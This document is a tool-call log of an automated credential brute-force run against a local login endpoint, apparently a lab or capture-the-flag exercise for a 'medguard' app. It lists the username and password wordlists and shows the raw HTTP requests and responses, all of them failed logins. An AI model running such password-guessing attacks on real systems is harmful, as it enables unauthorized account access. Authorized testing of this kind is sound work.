# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MoiqdRxhpf22BwoYhHiRzfKFdi
- **Identifier**: login_bruteforce_retry

## Parameters

### Parsed Parameters (YAML)

``````````yaml
body: '{"username":"{{params(u)}}","password":"{{params(p)}}"}'
concurrent: 5
content-type: application/json
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 60
method: POST
query: {}
redirect-times: 3
regexp-match: Login successful|userID|flag
runtime_id: e119de6d-4522-4e12-b239-d605f5525aca
timeout: 10
url: http://127.0.0.1:5003/login
variables:
    p:
        - admin
        - password
        - "123456"
        - admin123
        - medguard
        - doctor
        - nurse
        - prescription
        - letmein
        - "12345678"
    u:
        - admin
        - doctor
        - nurse
        - user
        - test
        - medguard
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 35,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Login successful|userID|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 39\r\n\r\n{\"username\":\"admin\",\"password\":\"admin\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 266,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2332574120.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 41,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Login successful|userID|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 40\r\n\r\n{\"username\":\"doctor\",\"password\":\"admin\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 267,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3821798356.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 45,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Login successful|userID|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 39\r\n\r\n{\"username\":\"nurse\",\"password\":\"admin\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 266,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1631710137.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 58,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Login successful|userID|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 38\r\n\r\n{\"username\":\"user\",\"password\":\"admin\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 265,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-618942679.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 51,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Login successful|userID|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 38\r\n\r\n{\"username\":\"test\",\"password\":\"admin\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 265,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1735647836.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 27,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Login successful|userID|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 42\r\n\r\n{\"username\":\"medguard\",\"password\":\"admin\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 269,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3670435379.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 33,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 7,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Login successful|userID|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 42\r\n\r\n{\"username\":\"admin\",\"password\":\"password\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 269,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-910797079.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 26,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 8,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Login successful|userID|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 43\r\n\r\n{\"username\":\"doctor\",\"password\":\"password\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 270,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-561514958.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 47,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 9,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Login successful|userID|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 42\r\n\r\n{\"username\":\"nurse\",\"password\":\"password\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 269,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-535683551.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 51,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 10,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Login successful|userID|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 41\r\n\r\n{\"username\":\"user\",\"password\":\"password\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 268,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2019830424.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 25,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 11,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Login successful|userID|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 41\r\n\r\n{\"username\":\"test\",\"password\":\"password\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 268,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1841340101.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 39,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 12,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Login successful|userID|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 45\r\n\r\n{\"username\":\"medguard\",\"password\":\"password\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 272,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-72837418.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34,
      "duration_ms": 44,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 13,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "Login successful|userID|flag",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/json\r\nContent-Length: 40\r\n\r\n{\"username\":\"admin\",\"password\":\"123456\"}",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 267,
      "request_truncated": false,
      "response": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1283036846.txt",
      "response_preview": "HTTP/1.1 401 UNAUTHORIZED\r\nServer: Werkzeug/3.0.3 Python/3.8.17\r\nDate: Mon, 30 Nov 2026 07:25:12 GMT\r\nContent-Type: application/json\r\nConnection: close\r\nContent-Length: 34\r\n\r\n{\"message\":\"Invalid credentials\"}\n",
      "response_received": true,
      "response_size": 209,
      "response_truncated": false,
      "status_code": 401,
      "transport_error": null,
      "url": "http://127.0.0.1:5003/login"
    },
    {
      "artifact_error": null,
      "body_size": 34

... [truncated 43293 tokens, 163196 bytes and 3868 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #40 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 28ms
request #40 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 38

{"username":"user","password":"nurse"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3897710564.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #41 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 29ms
request #41 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 38

{"username":"test","password":"nurse"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2224497615.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #42 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 20ms
request #42 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 42

{"username":"medguard","password":"nurse"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1015810883.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #43 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 20ms
request #43 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 46

{"username":"admin","password":"prescription"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1143611126.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #44 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 23ms
request #44 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 47

{"username":"doctor","password":"prescription"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2256708863.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #45 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 37ms
request #45 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 46

{"username":"nurse","password":"prescription"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2521834643.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #46 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 44ms
request #46 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 45

{"username":"user","password":"prescription"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1377200130.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #47 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 37ms
request #47 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 45

{"username":"test","password":"prescription"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1334980304.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #48 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 39ms
request #48 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 49

{"username":"medguard","password":"prescription"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2604306391.txt
Response:
